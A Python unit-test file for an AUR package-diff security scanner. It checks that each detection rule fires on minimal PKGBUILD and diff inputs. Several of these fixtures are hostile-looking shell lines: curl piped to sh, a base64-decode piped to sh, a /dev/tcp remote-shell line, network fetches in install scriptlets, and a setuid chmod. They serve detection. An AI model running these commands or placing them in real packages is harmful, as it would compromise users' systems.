from __future__ import annotations

import unittest
from dataclasses import fields

from aur_diff_sentinel.correlation import DEPENDENCY_ADDED_IDS, DEPENDENCY_RISK_SIGNALS
from aur_diff_sentinel.models import Severity
from aur_diff_sentinel.pkgbuild_syntax import ArrayValue
from aur_diff_sentinel.rule_catalog import CATALOG, diff_finding, rule_finding
from aur_diff_sentinel.scanner import scan_diff_text, scan_text


def _added_file(filename: str, *lines: str) -> str:
    return "\n".join([
        f"diff --git a/{filename} b/{filename}", "new file mode 100644", "--- /dev/null", f"+++ b/{filename}",
        f"@@ -0,0 +1,{len(lines)} @@", *(f"+{line}" for line in lines), "",
    ])


def _changed(removed: str, added: str, *context: str) -> str:
    """The diff of a PKGBUILD that replaces one line, or only adds or removes it."""
    body = [f" {line}" for line in context]
    body += [f"-{removed}"] if removed else []
    body += [f"+{added}"] if added else []
    old, new = len(context) + bool(removed), len(context) + bool(added)
    return "\n".join([
        "diff --git a/PKGBUILD b/PKGBUILD", "--- a/PKGBUILD", "+++ b/PKGBUILD",
        f"@@ -1,{old} +1,{new} @@", *body, "",
    ])


INSTALL_IN_TMP = _added_file("x.install", "post_install() {", "  cd /tmp && npm install x", "}")
A, B = "a" * 64, "b" * 64

# The smallest input that shows each rule of a whole file: the name of the file and its text.
SCANS = {
    "eval-used": ("PKGBUILD", 'eval "$x"'),
    "curl-pipe-shell": ("PKGBUILD", "curl https://e.org/x | sh"),
    "setuid-permission": ("PKGBUILD", "chmod 4755 x"),
    "privilege-command": ("PKGBUILD", "sudo true"),
    "install-script": ("PKGBUILD", "install=x.install"),
    "pacman-hook-exec": ("x.hook", "Exec = /usr/bin/true"),
    "shell-c": ("PKGBUILD", 'bash -c "$x"'),
    "source-command": ("PKGBUILD", "source ./x"),
    "decoded-pipe-shell": ("PKGBUILD", "base64 -d x | sh"),
    "inline-interpreter-command": ("PKGBUILD", "python -c 'x'"),
    "scriptlet-package-manager": ("x.install", "post_install() {\n  npm install x\n}"),
    "direct-exec-package-manager": ("PKGBUILD", "npx x"),
    "network-in-build": ("PKGBUILD", "build() {\n  curl -O https://e.org/x\n}"),
    "network-in-scriptlet": ("x.install", "post_install() {\n  curl -O https://e.org/x\n}"),
    "remote-shell": ("PKGBUILD", "exec 5<>/dev/tcp/e.org/99"),
    "writes-outside-pkgdir": ("PKGBUILD", "package() {\n  touch /etc/x\n}"),
    "checksum-skip": ("PKGBUILD", "source=(a)\nsha256sums=(SKIP)"),
    "array-subscript-unresolved": ("PKGBUILD", "source=([x]=a)"),
    "array-expansion-too-large": ("PKGBUILD", "source=({1..999999})"),
    "array-assigned-indirectly": ("PKGBUILD", "read -ra source <<< x"),
    "array-syntax-unsupported": ("PKGBUILD", "source=(a{b,c})"),
    "temporary-directory-package-install": ("x.install", "post_install() {\n  cd /tmp && npm install x\n}"),
}
# The same for the rules that compare two versions: a diff.
DIFFS = {
    "source-url-added": _changed("", "source=(https://e.org/x)"),
    "https-to-http-downgrade": _changed("source=(https://e.org/x)", "source=(http://e.org/x)"),
    "source-domain-changed": _changed("source=(https://e.org/x)", "source=(https://f.org/x)"),
    "source-owner-changed": _changed("source=(https://github.com/a/x)", "source=(https://github.com/b/x)"),
    "vcs-ref-unpinned": _changed("source=(git+https://e.org/x#tag=1)", "source=(git+https://e.org/x)"),
    "checksum-array-removed": _changed(f"sha256sums=({A})", ""),
    "checksum-algorithm-weakened": _changed(f"sha256sums=({A})", f"md5sums=({A[:32]})"),
    "checksum-count-mismatch": _changed(f"sha256sums=({A})", f"sha256sums=({A} {B})", "source=(a)"),
    "checksum-skip-added": _changed(f"sha256sums=({A})", "sha256sums=(SKIP)", "source=(a)"),
    "install-script-added": _added_file("x.install", "x"),
    "pacman-hook-added": _added_file("x.hook", "x"),
    "aur-metadata-executable-added": _added_file("x", "#!/bin/sh"),
    "aur-metadata-elf-added": _added_file("x", "\x7fELF"),
    "dependency-added": _changed("", "depends=(glibc)"),
    "javascript-tooling-dependency-added": _changed("", "depends=(npm)"),
    "build-tool-dependency-added": _changed("", "depends=(cargo)"),
    "aur-dependency-added": _changed("", "depends=(x-git)"),
    "dependency-moved": _changed("depends=(glibc)", "makedepends=(glibc)"),
    "dependency-removed": _changed("depends=(glibc)", "depends=()"),
    "suspicious-live-install-sequence": _changed("", "depends=(npm)") + INSTALL_IN_TMP,
    "dependency-with-risk-signals": _changed("", "depends=(glibc)") + INSTALL_IN_TMP,
}


class RuleCatalogTests(unittest.TestCase):
    def test_the_catalog_holds_the_public_rules_and_no_other(self) -> None:
        # A rule ID is part of the 1.x contract: it is not renamed or removed.
        self.assertEqual(set(CATALOG), set(SCANS) | set(DIFFS))
        self.assertFalse(set(SCANS) & set(DIFFS))

    def test_every_rule_is_reported(self) -> None:
        found = {rule_id: scan_text(text, filename=filename) for rule_id, (filename, text) in SCANS.items()}
        found |= {rule_id: scan_diff_text(text) for rule_id, text in DIFFS.items()}
        for rule_id, findings in found.items():
            with self.subTest(rule_id=rule_id):
                texts = [f"{finding.message} {finding.hint}" for finding in findings if finding.rule_id == rule_id]
                self.assertTrue(texts)
                for text in texts:
                    self.assertNotRegex(text, r"\{\w*\}", "a name in braces was not filled")

    def test_every_text_is_written(self) -> None:
        for rule_id, info in CATALOG.items():
            for name in (field.name for field in fields(info)):
                with self.subTest(rule_id=rule_id, field=name):
                    self.assertTrue(getattr(info, name))

    def test_the_rules_that_are_combined_exist(self) -> None:
        self.assertLessEqual(DEPENDENCY_ADDED_IDS | DEPENDENCY_RISK_SIGNALS, set(CATALOG))

    def test_a_value_from_the_package_is_not_read_as_a_field(self) -> None:
        text = _changed("source=(https://e.org/x)", "source=(https://{old}{0}/x)")
        found = [f for f in scan_diff_text(text) if f.rule_id == "source-domain-changed"]

        self.assertEqual([f.message for f in found], ["Source domain changed from e.org to {old}{0}"])

    def test_severity_message_and_hint_replace_those_of_the_catalog(self) -> None:
        place = {"line_number": 1, "line_content": "x"}
        default = rule_finding("checksum-skip", **place)
        other = rule_finding("checksum-skip", severity=Severity.LOW, message="{m}", hint="{h}", **place)
        info = CATALOG["checksum-skip"]

        self.assertEqual((default.severity, default.message, default.hint), (info.severity, info.message, info.hint))
        self.assertEqual((other.severity, other.message, other.hint), (Severity.LOW, "{m}", "{h}"))

    def test_a_diff_finding_needs_an_added_or_removed_value(self) -> None:
        value = ArrayValue(name="source", value="a", index=0, line_number=1, line_content="source=(a)", sign=" ")

        with self.assertRaises(ValueError):
            diff_finding("source-url-added", value)
